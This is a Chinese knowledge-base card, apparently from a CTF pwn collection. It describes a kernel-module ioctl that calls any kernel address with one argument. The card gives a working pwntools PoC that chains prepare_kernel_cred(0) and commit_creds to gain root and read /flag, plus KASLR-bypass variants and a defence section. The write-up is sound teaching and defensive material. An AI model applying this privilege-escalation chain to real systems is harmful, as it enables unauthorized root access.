---
id: ctf-pwn-kernel-module-ioctl-arbitrary-call-arg-return-chain-commit-creds
title: 内核模块 ioctl 暴露“任意内核地址 + 实参”调用并回显返回值：无 KASLR 下按 vmlinux 符号先调 prepare_kernel_cred(0) 取其返回的 cred 指针，再调 commit_creds(cred) 提权读 flag
type: scenario
domain: ctf
path: ctf/pwn
technique: kernel-module-ioctl-arbitrary-kernel-call-arg-return-chain-commit-creds
tags:
- ctf/pwn
- kernel
- kernel-module
- ioctl
- arbitrary-call
- commit-creds
- no-kaslr
- vmlinux
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1414
  verified_at: '2026-12-20T08:43:48+08:00'
  notes: '已对照原文交互日志与脚本核对：ioctl nr 900 调用内核地址+实参并回显返回值（It is: ...）、vmlinux 符号地址 prepare_kernel_cred/commit_creds 两步链（先取 cred 指针再作实参）、uid=0 后读 /flag 均与原文一致；PoC 按菜单交互整理，未复跑。'
url: /docs/ctf/pwn/ctf-pwn-kernel-module-ioctl-arbitrary-call-arg-return-chain-commit-creds/
draft: false
kb_aliases:
- 内核模块任意函数调用
- ioctl 调用内核地址回显返回值
- prepare_kernel_cred commit_creds 两步链
- 无 KASLR 内核函数调用提权
- Call 菜单 内核地址 实参
---

## 一句话结论

菜单式内核模块题提供一个 `Call` 选项（ioctl 命令号 900）：用户提交一个内核地址和一个实参，模块把它当函数指针直接调用并把返回值回显。无 KASLR 时用 vmlinux 导出的符号地址先调 `prepare_kernel_cred(0)`，从回显拿到新 cred 指针（如 `ffff88000212c0c0`），再把该指针作为实参调 `commit_creds(cred)`——当前进程 uid 变 0，随后用菜单的读文件功能读 `/flag`。

## 原理

- **任意内核函数调用原语**：模块的 ioctl 处理函数在命令号 900 时把用户传入的两项参数 `(fun, arg)` 直接当函数地址和参数调用，不校验地址是否在白名单内，并打印返回值。这等价于"任意内核函数调用 + 单实参可控 + 返回值可读"。
- **为什么无 KASLR 就直接能调**：内核未开 KASLR 时内核镜像基址固定（x86_64 下 `prepare_kernel_cred` / `commit_creds` 地址就是 vmlinux 中的符号地址，如 `0xffffffff8104ee50` / `0xffffffff8104e9d0`）；内核提供的 vmlinux（含符号）可直接由 pwntools 的 `ELF.sym[...]` 读出地址。
- **为什么分两步**：`prepare_kernel_cred(NULL)` 创建一个具有 root 全权限的新 cred 并返回指针；`commit_creds(struct cred *)` 把当前进程的 credentials 换成该 cred。经典组合 `commit_creds(prepare_kernel_cred(0))` 在 C 里是嵌套调用，但该接口一次只能传一个实参，无法直接嵌套——**返回值回显**把 `prepare_kernel_cred(0)` 的结果带出来，作为第二次 `Call` 的实参传给 `commit_creds`。
- **SMEP/SMAP 不拦截**：两次调用目标都是合法内核地址，传的是 cred 指针值而非用户页代码。
- 菜单里的显示 uid 与按文件名读文件用于验证与收尾（读 `/flag`）。

## 触发条件

- 内核模块通过 `/proc` 或 `/dev` 设备暴露 ioctl，其中某个命令（如 900）将用户传入的值当内核函数地址调用且不做校验；
- 内核未开启 KASLR（或有内核基址泄露途径）；
- 有 vmlinux 或 `/proc/kallsyms` 可解析 `prepare_kernel_cred` / `commit_creds` 符号地址；
- 普通用户对设备文件有 open/ioctl 权限。

## 利用步骤

1. 逆向模块与 vmlinux：确认 ioctl 命令号 900 接收（内核地址, 实参）并 `call` 之、打印返回值；用 `ELF("./vmlinux").sym` 读出 `prepare_kernel_cred` 与 `commit_creds` 地址。
2. 菜单选 `Call`，地址=prepare_kernel_cred 地址，实参=0；从 "It is: ..." 回显记录返回的 cred 指针（如 `ffff88000212c0c0`）。
3. 再次选 `Call`，地址=commit_creds 地址，实参=上一步的 cred 指针（回显 0）。
4. 菜单查看 uid，确认变成 `uid=0(root)`；再用读文件选项读 `/flag`。

## PoC

```python
from pwn import *
p = remote(host, port)
vmlinux = ELF("./vmlinux", checksec=False)
pkc = vmlinux.sym['prepare_kernel_cred']
cc  = vmlinux.sym['commit_creds']

p.recvuntil(b'> '); p.sendline(b'1')                 # 1. Call
p.recvuntil(b'> '); p.sendline(str(pkc).encode())    # 内核地址
p.recvuntil(b'> '); p.sendline(b'0')                 # 实参 0
p.recvuntil(b'It is: ')
cred = int(p.recvline().strip(), 16)                 # 回显的 cred 指针

p.recvuntil(b'> '); p.sendline(b'1')                 # 再 Call
p.recvuntil(b'> '); p.sendline(str(cc).encode())
p.recvuntil(b'> '); p.sendline(str(cred).encode())   # 实参 = cred 指针

p.recvuntil(b'> '); p.sendline(b'2')                 # 2. 查看 uid -> uid=0(root)
p.recvuntil(b'> '); p.sendline(b'3')                 # 3. 读文件
p.recvuntil(b'> '); p.sendline(b'/flag')
print(p.recvline())
```

说明：PoC 按原文交互与地址整理（符号地址为原题 vmlinux），未在本机复跑。

## 变体与关联

- [[binary-pwn-kernel-module-ioctl-user-function-pointer-call]]：同族卡——ioctl 把用户传入的 arg 当函数指针直接 call（固定参数 `&unk_298, file`），无 KASLR 时调用模块内 `win`。本卡差异：接口允许指定**任意内核地址 + 任意单个实参并回显返回值**，因此不必依赖模块内后门函数，而是用 vmlinux 符号链式调用 `prepare_kernel_cred(0)` → `commit_creds(cred)`。
- [[binary-pwn-kernel-module-ioctl-magic-commit-creds]]：固定命令码 + 魔数触发模块内部 `commit_creds(prepare_kernel_cred(NULL))`，不需要攻击者自己传函数地址。
- 变体：接口若不回显返回值，可改用内核读写原语或一次调用能完成提权的函数；若 KASLR 开启，先从 `/proc/kallsyms`、dmesg、`/sys/module/<name>/sections/.text` 或模块内泄露拿基址再算符号；若只有一个可控实参且无返回，可找符合调用约定的 gadget 或改走内核 ROP。

## 检测与防御

- **代码审计**：禁止把用户传入的地址当函数指针调用；回调应使用固定函数表 + 索引，ioctl 参数做区间/类型校验。
- **内核加固**：开启 KASLR、SMEP/SMAP、CFI；限制 `/proc/kallsyms` 与 dmesg 读取；启用模块签名与 lockdown。
- **检测**：审计内核模块 ioctl 中的间接调用；监控普通进程对设备发出指向内核地址/符号区的 ioctl 参数及随后 uid 变 0、读取 `/flag` 的行为。
- **边界**：这是内核模块/教学题的设计缺陷场景，真实系统通常不提供此类接口。
